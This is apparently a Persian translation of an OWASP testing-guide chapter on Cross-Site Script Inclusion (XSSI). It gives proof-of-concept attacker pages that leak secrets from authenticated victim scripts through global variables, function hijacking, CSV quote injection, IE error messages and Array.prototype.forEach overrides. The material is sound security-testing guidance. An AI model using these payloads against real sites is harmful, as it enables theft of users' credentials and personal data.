# آزمایش گنجاندن اسکریپت بین‌سایتی

*Testing for Cross Site Script Inclusion*

|شناسه|
|---|
|WSTG-CLNT-13|

## خلاصه

آسیب‌پذیری گنجاندن اسکریپت بین‌سایتی (XSSI) امکان نشت دادهٔ حساس را از مرزهای بین‌مبدأ یا بین‌دامنه‌ای فراهم می‌کند. دادهٔ حساس می‌تواند شامل داده‌های مرتبط با احراز هویت (وضعیت‌های ورود، کوکی‌ها، توکن‌های احراز هویت، شناسه‌های نشست و غیره) یا اطلاعات شخصی و حساس کاربر (نشانی ایمیل، شماره تلفن، جزئیات کارت اعتباری، شماره تأمین اجتماعی و غیره) باشد. XSSI حمله‌ای سمت کاربر و شبیه جعل درخواست بین‌سایتی (CSRF) است، اما هدف متفاوتی دارد. در حالی که CSRF از بافت کاربر احراز هویت‌شده برای اجرای اقدامات تغییر‌دهندهٔ وضعیت در صفحهٔ قربانی استفاده می‌کند (مثل انتقال پول به حساب مهاجم، تغییر سطح دسترسی‌ها، بازنشانی رمز عبور و غیره)، XSSI از جاوااسکریپت سمت کاربر برای نشت دادهٔ حساس از نشست‌های احراز هویت‌شده بهره می‌گیرد.

به‌صورت پیش‌فرض، وب‌سایت‌ها فقط اگر از یک مبدأ باشند اجازهٔ دسترسی به داده را دارند. این یک اصل کلیدی امنیت برنامه است و توسط سیاست same-origin اداره می‌شود (که در [RFC 6454](https://tools.ietf.org/html/rfc6454) تعریف شده است). مبدأ به‌صورت ترکیب طرح URI (HTTP یا HTTPS)، نام میزبان و شماره پورت تعریف می‌شود. اما، این سیاست برای گنجاندن تگ `<script>` در HTML صادق نیست. این استثنا لازم است، چون بدون آن وب‌سایت‌ها نمی‌توانستند خدمات شخص ثالث را مصرف کنند، تحلیل ترافیک انجام دهند یا از پلتفرم‌های تبلیغاتی استفاده کنند و غیره.

وقتی مرورگر وب‌سایتی دارای تگ `<script>` را باز می‌کند، منابع از دامنه‌های دیگر نیز بازیابی می‌شوند و سپس در همان بافت سایت دربرگیرنده اجرا می‌گردند که این موضوع فرصت نشت دادهٔ حساس را فراهم می‌سازد. در بیشتر موارد این کار با جاوااسکریپت انجام می‌شود، اما لازم نیست منبع اسکریپت حتماً یک فایل جاوااسکریپت با نوع `text/javascript` یا پسوند `.js` باشد.

آسیب‌پذیری‌های مرورگرهای قدیمی (IE9/10) اجازهٔ نشت داده از طریق پیام‌های خطای جاوااسکریپت در زمان اجرا را می‌دادند، اما آن آسیب‌پذیری‌ها اکنون توسط فروشندگان وصله شده‌اند و کم‌ارتباط‌تر قلمداد می‌شوند. با تنظیم ویژگی charset تگ `<script>`، مهاجم یا آزمایش‌کننده می‌تواند کدگذاری UTF-16 را اجبار کند و در برخی موارد اجازهٔ نشت داده برای قالب‌های دادهٔ دیگر (مثل JSON) را بدهد. برای اطلاعات بیشتر دربارهٔ این حملات، به [حملات XSSI مبتنی بر شناسه](https://www.mbsd.jp/Whitepaper/xssi.pdf) مراجعه کنید.

## اهداف آزمایش

- پیدا کردن دادهٔ حساس در سراسر سیستم.
- ارزیابی نشت دادهٔ حساس از طریق تکنیک‌های مختلف.

## روش انجام آزمایش

### جمع‌آوری داده با نشست‌های کاربری احراز هویت‌شده و احراز هویت‌نشده

شناسایی کنید کدام نقاط پایانی مسئول ارسال دادهٔ حساس هستند و چه پارامترهایی لازم دارند، و همهٔ پاسخ‌های جاوااسکریپت ایستا و پویای مرتبط با نشست‌های کاربری احراز هویت‌شده را بیابید. توجه ویژه‌ای به دادهٔ حساسی داشته باشید که با [JSONP](https://en.wikipedia.org/wiki/JSONP) ارسال می‌شود. برای یافتن پاسخ‌های جاوااسکریپت تولیدشده به‌صورت پویا، درخواست‌های احراز هویت‌شده و احراز هویت‌نشده بفرستید و آن‌ها را مقایسه کنید. اگر متفاوت باشند، پاسخ پویاست؛ در غیر این صورت ایستا است. برای ساده‌سازی این کار می‌توانید از ابزاری مثل [افزونهٔ پروکسی Burp از Veit Hailperin](https://github.com/luh2/DetectDynamicJS) استفاده کنید. مطمئن شوید علاوه بر جاوااسکریپت، سایر انواع فایل را نیز بررسی می‌کنید؛ زیرا XSSI به فایل‌های جاوااسکریپت محدود نیست.

### تعیین این‌که آیا دادهٔ حساس می‌تواند با جاوااسکریپت نشت کند یا نه

آزمایش‌کنندگان باید کد را برای شناسایی روش‌های زیرِ نشت داده از طریق آسیب‌پذیری‌های XSSI تحلیل کنند:

1. متغیرهای سراسری
2. پارامترهای سراسری تابع
3. سرقت CSV (مقادیر جدا‌شده با ویرگول) با نقل‌قول‌ها
4. خطاهای زمان اجرای جاوااسکریپت
5. زنجیره‌سازی پروتوتایپ با استفاده از `this`

### 1. نشت دادهٔ حساس از طریق متغیرهای سراسری

یک کلید API در فایل جاوااسکریپت `https://victim.com/internal/api.js` روی وب‌سایت قربانی (`victim.com`) ذخیره شده است که فقط برای کاربران احراز هویت‌شده در دسترس است. مهاجم وب‌سایت `attackingwebsite.com` را پیکربندی می‌کند و با تگ `<script>` به آن فایل جاوااسکریپت ارجاع می‌دهد.

در ادامه محتوای `https://victim.com/internal/api.js` آمده است:

```javascript
(function() {
  window.secret = "supersecretUserAPIkey";
})();
```

سایت حمله، `attackingwebsite.com`، یک `index.html` با کد زیر دارد:

```html
<!DOCTYPE html>
<html>
  <head>
    <title>Leaking data via global variables</title>
  </head>
  <body>
    <h1>Leaking data via global variables</h1>
    <script src="https://victim.com/internal/api.js"></script>
    <div id="result">
    </div>
    <script>
      var div = document.getElementById("result");
      div.innerHTML = "Your secret data <b>" + window.secret + "</b>";
    </script>
  </body>
</html>
```

در این مثال، قربانی با `victim.com` احراز هویت شده است. مهاجم قربانی را از طریق مهندسی اجتماعی، ایمیل‌های فیشینگ و غیره به `attackingwebsite.com` می‌کشاند. مرورگر قربانی بعد `api.js` را بازیابی می‌کند و در نتیجه دادهٔ حساس از طریق متغیر سراسری جاوااسکریپت نشت می‌کند و با `innerHTML` نمایش داده می‌شود.

### 2. نشت دادهٔ حساس از طریق پارامترهای سراسری تابع

این مثال شبیه مثال قبلی است، با این تفاوت که در این مورد `attackingwebsite.com` از یک تابع سراسری جاوااسکریپت برای استخراج دادهٔ حساس با بازنویسی تابع سراسری جاوااسکریپت قربانی استفاده می‌کند.

در ادامه محتوای `https://victim.com/internal/api.js` آمده است:

```javascript
(function() {
  var secret = "supersecretAPIkey";
  window.globalFunction(secret);
})();
```

سایت حمله، `attackingwebsite.com`، یک `index.html` با کد زیر دارد:

```html
<!DOCTYPE html>
<html>
  <head>
    <title>Leaking data via global function parameters</title>
  </head>
  <body>
    <div id="result">
    </div>
    <script>
      function globalFunction(param) {
        var div = document.getElementById("result");
        div.innerHTML = "Your secret data: <b>" + param + "</b>";
      }
    </script>
    <script src="https://victim.com/internal/api.js"></script>
  </body>
</html>
```

آسیب‌پذیری‌های XSSI دیگری هم وجود دارند که می‌توانند به نشت دادهٔ حساس منجر شوند؛ یا از طریق زنجیره‌های پروتوتایپ جاوااسکریپت، یا فراخوانی‌های سراسری تابع. برای اطلاعات بیشتر دربارهٔ این حملات، به [The Unexpected Dangers of Dynamic JavaScript](https://www.usenix.org/system/files/conference/usenixsecurity15/sec15-paper-lekies.pdf) مراجعه کنید.

### 3. نشت دادهٔ حساس از طریق سرقت CSV با نقل‌قول‌ها

برای نشت داده، مهاجم/آزمایش‌کننده باید بتواند کد جاوااسکریپت را در دادهٔ CSV تزریق کند. مثال‌کد زیر بخشی از مقالهٔ سفید [حملات XSSI مبتنی بر شناسه](https://www.mbsd.jp/Whitepaper/xssi.pdf) از Takeshi Terada است.

```text
HTTP/1.1 200 OK
Content-Type: text/csv
Content-Disposition: attachment; filename="a.csv"
Content-Length: xxxx

1,"___","aaa@a.example","03-0000-0001"
2,"foo","bbb@b.example","03-0000-0002"
...
98,"bar","yyy@example.net","03-0000-0088"
99,"___","zzz@example.com","03-0000-0099"
```

در این مثال، با استفاده از ستون‌های `___` به‌عنوان نقاط تزریق و وارد کردن رشته‌های جاوااسکریپت به‌جای آن‌ها نتیجهٔ زیر حاصل می‌شود.

```text
1,"\"",$$$=function(){/*","aaa@a.example","03-0000-0001"
2,"foo","bbb@b.example","03-0000-0002"
...
98,"bar","yyy@example.net","03-0000-0088"
99,"*/}//","zzz@example.com","03-0000-0099"
```

[Jeremiah Grossman در سال 2006 دربارهٔ آسیب‌پذیری مشابهی در Gmail نوشت](https://blog.jeremiahgrossman.com/2006/01/advanced-web-attack-techniques-using.html) که اجازهٔ استخراج مخاطبان کاربر در JSON را می‌داد. در این مورد، داده از Gmail دریافت می‌شد و توسط موتور جاوااسکریپت مرورگر با استفاده از یک سازندهٔ ارجاع‌نشدهٔ Array برای نشت داده تجزیه می‌شد. مهاجم می‌توانست با تعریف و بازنویسی سازندهٔ داخلی Array مثل این، به این Array با دادهٔ حساس دسترسی پیدا کند:

```html
<!DOCTYPE html>
<html>
  <head>
    <title>Leaking gmail contacts via JSON </title>
  </head>
  <body>
    <script>
      function Array() {
        // steal data
      }
    </script>
    <script src="http://mail.google.com/mail/?_url_scrubbed_"></script>
  </body>
</html>
```

### 4. نشت دادهٔ حساس از طریق خطاهای زمان اجرای جاوااسکریپت

مرورگرها معمولاً [پیام‌های خطای جاوااسکریپت استانداردشده‌ای](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Errors) ارائه می‌دهند. اما در IE9/10 پیام‌های خطای زمان اجرا جزئیات بیشتری داشتند که می‌توانست برای نشت داده به کار رود. مثلاً وب‌سایت `victim.com` محتوای زیر را در نشانی `http://victim.com/service/csvendpoint` برای کاربران احراز هویت‌شده ارائه می‌دهد:

```text
HTTP/1.1 200 OK
Content-Type: text/csv
Content-Disposition: attachment; filename="a.csv"
Content-Length: 13

1,abc,def,ghi
```

این آسیب‌پذیری را می‌توان با مورد زیر بهره‌برداری کرد:

```html
<!--error handler -->
<script>window.onerror = function(err) {alert(err)}</script>
<!--load target CSV -->
<script src="http://victim.com/service/csvendpoint"></script>
```

وقتی مرورگر تلاش می‌کند محتوای CSV را به‌عنوان جاوااسکریپت نمایش دهد، شکست می‌خورد و دادهٔ حساس را نشت می‌کند:

![پیام خطای زمان اجرای جاوااسکریپت](images/XSSI1.jpeg)\
*شکل 4.11.13-1: پیام خطای زمان اجرای جاوااسکریپت*

### 5. نشت دادهٔ حساس از طریق زنجیره‌سازی پروتوتایپ با استفاده از `this`

در جاوااسکریپت، محدودهٔ (Scope) کلیدواژهٔ `this` به‌صورت پویا تعیین می‌شود. یعنی اگر تابعی روی یک شیء فراخوانی شود، `this` به همان شیء اشاره می‌کند؛ حتی اگر خود تابع متعلق به آن شیء نباشد. از این رفتار می‌توان برای نشت داده استفاده کرد. در مثال زیر از [صفحهٔ نمایشی Sebastian Leike](http://sebastian-lekies.de/leak/)، دادهٔ حساس در یک Array ذخیره شده است. مهاجم می‌تواند `Array.prototype.forEach` را با تابعی تحت کنترل خود بازنویسی کند. اگر بخشی از کد تابع `forEach` را روی آرایه‌ای حاوی مقادیر حساس فراخوانی نماید، تابع مهاجم با مقدار `this` اشاره‌کننده به شیء حاوی دادهٔ حساس فراخوانی خواهد شد.

در ادامه بخشی از یک فایل جاوااسکریپت حاوی دادهٔ حساس، `javascript.js`، آمده است:

```javascript
...
(function() {
  var secret = ["578a8c7c0d8f34f5", "345a8b7c9d8e34f5"];

  secret.forEach(function(element) {
    // do something here
  });  
})();
...
```

دادهٔ حساس را می‌توان با کد جاوااسکریپت زیر نشت داد:

```html
...
 <div id="result">

    </div>
    <script>
      Array.prototype.forEach = function(callback) {
        var resultString = "Your secret values are: <b>";
        for (var i = 0, length = this.length; i < length; i++) {
          if (i > 0) {
            resultString += ", ";
          }
          resultString += this[i];
        }
        resultString += "</b>";
        var div = document.getElementById("result");
        div.innerHTML = resultString;
      };
    </script>
    <script src="http://victim.com/..../javascript.js"></script>
...
```
